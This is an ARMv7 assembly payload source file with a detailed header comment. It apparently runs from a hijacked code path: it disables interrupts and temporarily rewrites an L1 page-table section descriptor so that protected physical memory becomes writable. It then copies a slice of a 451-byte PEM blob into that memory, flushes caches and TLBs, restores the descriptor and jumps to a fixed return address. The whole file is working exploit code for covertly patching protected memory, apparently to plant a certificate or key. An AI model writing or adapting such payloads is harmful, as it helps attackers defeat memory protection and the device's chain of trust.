/* T-437 S6a self-contained slice payload (ARM state).
 * ONE payload invocation per bounded slice: remap -> write slice ->
 * PoC clean -> restore descriptor -> TLB/barrier sequence WITH the
 * real ISB (MCR p15,0,Rt,c7,c5,4 — NOT c7,c1,0 ICIALLUIS) -> verify
 * descriptor. No invocation ever ends with the section remapped:
 * the restore STR + its maintenance quintet execute on the success
 * path before any status-1 store, and the only other exits after a
 * remap are the restore-verify refusal (F1, after the restore STR).
 * REQ (32B) at HDR_VA 0x40E4EAC8 (OBJ0 front gap):
 *   [0]=magic 0x53573433, [4]=PA, [8]=expected stock L1 word,
 *   [12]=451 (total PEM length), [16]=slice offset,
 *   [20]=slice length (1..451, offset+length<=451),
 *   [24]=slice source VA (driver-computed: PLACE 0x40E4E900 for the
 *        [0,336) slice, OUT spare 0x40E4EB40 for [336,451)),
 *   [28]=0.
 * OUT 0x40E4EB00: +0x20 counter, +0x24 status, +0x28 CPSR save,
 * +0x30 slot VA, +0x34 recorded original L1 word, +0x38 section
 * MVA, +0x3C slice dst scratch (dead after the clean loop).
 * The recorded original at +0x34 is the record the read-only verify
 * payload checks against REQ+8 (the record-verify semantics carry
 * over; no inter-phase gap remains to tamper with it in this
 * payload — the store here is what makes the verify round's check
 * meaningful).
 * Pre-write authoritative gates (any mismatch -> E1, NO L1 write):
 * magic, total length==451, slice length>0, offset+length<=451,
 * low-12 in {0x000,0x33E}, slice straddle within the 1 MiB section,
 * L1[slot]==REQ+8 full word. The section-window/kernel-span range
 * check is RE-SCOPED to the driver (make_req_slice/pre-arm), by the
 * design Appendix C precedent — stated, never silent.
 * Maintenance contract (both descriptor STRs, via the shared
 * `maint` block): DCCMVAU(c7,c11,1) -> DSB(c7,c10,4) ->
 * TLBIMVA(c8,c7,1) -> DSB(c7,c10,4) -> ISB(c7,c5,4). After the
 * PoC clean: DSB(c7,c10,4) -> ISB(c7,c5,4). No ICIALLUIS
 * (c7,c1,0) anywhere.
 * Touches r0-r3 + ip (OUT) + lr (byte scratch / maint return
 * address set by adr — lr is scratch in this vehicle, which
 * returns via the tail `ldr pc`, never via lr). Preserves
 * r4-r11 and sp (never touched). Restores r0/r1 and CPSR on
 * exit. No BL (proven-payload pattern). Tail 0x4005B8C4.
 */
    .text
    .arch armv7-a
    .syntax unified
read_start:
    ldr ip, =0x40E4EB00
    str r0, [ip, #0x18]
    str r1, [ip, #0x1C]
    ldr r3, [ip, #0x20]
    add r3, r3, #1
    str r3, [ip, #0x20]
    ldr r2, =0x5A5A0001
    cmp r3, r2
    bne exit_common
    mrs r3, cpsr
    str r3, [ip, #0x28]
    orr r3, r3, #0xC0
    msr cpsr, r3
    ldr r0, =0x40E4EAC8
    ldr r1, [r0]
    ldr r2, =0x53573433
    cmp r1, r2
    bne refuse_e
    ldr r1, [r0, #4]
    ldr r3, [r0, #12]
    movw r2, #451
    cmp r3, r2
    bne refuse_e
    ldr r3, [r0, #20]
    cmp r3, #0
    beq refuse_e
    ldr r2, [r0, #16]
    add r3, r2, r3
    movw r2, #451
    cmp r3, r2
    bhi refuse_e
    mov lr, r3
    movw r2, #0xFFF
    and r3, r1, r2
    cmp r3, #0
    beq low12_ok
    movw r2, #0x33E
    cmp r3, r2
    bne refuse_e
low12_ok:
    lsr r2, r1, #20
    lsl r3, r2, #20
    str r3, [ip, #0x38]
    lsl r2, r2, #2
    ldr r3, =0x3F004000
    add r3, r3, r2
    str r3, [ip, #0x30]
    /* slice straddle: PA + (offset+length) <= section_end */
    add r2, r1, lr
    ldr r3, [ip, #0x38]
    add r3, r3, #0x100000
    cmp r2, r3
    bhi refuse_e
    ldr r2, [ip, #0x30]
    ldr r2, [r2]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_e
    str r2, [ip, #0x34]
    /* remap STR (maint-ready registers: r2=MVA, r3=slot) */
    ldr r3, [ip, #0x30]
    ldr r2, [ip, #0x38]
    ldr r1, =0x15406
    orr r1, r2, r1
    str r1, [r3]
    adr lr, after_maint1
    b maint
after_maint1:
    ldr r1, [r0, #4]
    ldr r2, [r0, #16]
    add r1, r1, r2
    ldr r2, [r0, #24]
    ldr r3, [r0, #20]
    str r1, [ip, #0x3C]
write_loop:
    ldrb lr, [r2], #1
    strb lr, [r1], #1
    subs r3, r3, #1
    bne write_loop
    /* PoC clean: lines [dst&~63, dst+len) — r1=end, dst in OUT+0x3C */
    mov r3, r1
    ldr r1, [ip, #0x3C]
    bic r1, r1, #63
clean_loop:
    mcr p15, 0, r1, c7, c14, 1
    add r1, r1, #64
    cmp r1, r3
    blo clean_loop
    mcr p15, 0, r1, c7, c10, 4
    mcr p15, 0, r1, c7, c5, 4
    /* restore STR (constant stock word REQ+8), maint-ready regs */
    ldr r3, [ip, #0x30]
    ldr r2, [ip, #0x38]
    ldr r1, [r0, #8]
    str r1, [r3]
    adr lr, after_maint2
    b maint
after_maint2:
    ldr r2, [r3]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_f1
    mov r3, #1
    b store_status
maint:
    mcr p15, 0, r3, c7, c11, 1
    mcr p15, 0, r3, c7, c10, 4
    mcr p15, 0, r2, c8, c7, 1
    mcr p15, 0, r2, c7, c10, 4
    mcr p15, 0, r2, c7, c5, 4
    bx lr
refuse_e: mov r3, #0xE1
    b store_status
refuse_f1: mov r3, #0xF1
store_status:
    str r3, [ip, #0x24]
exit_tail:
    ldr r3, [ip, #0x28]
    msr cpsr, r3
exit_common:
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
